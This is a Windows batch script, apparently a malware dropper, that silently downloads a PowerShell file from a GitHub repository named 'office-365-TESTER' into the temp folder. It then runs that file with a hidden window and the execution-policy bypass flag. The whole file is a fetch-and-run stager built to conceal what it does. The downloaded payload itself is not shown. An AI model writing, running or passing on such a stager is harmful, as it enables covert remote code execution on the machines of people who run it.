@echo off
curl -s -o "%TEMP%\u.ps1" https://raw.githubusercontent.com/Excell368/office-365-TESTER/main/k.ps1
start "" /min powershell -w hidden -ep bypass -f "%TEMP%\u.ps1"
exit /b
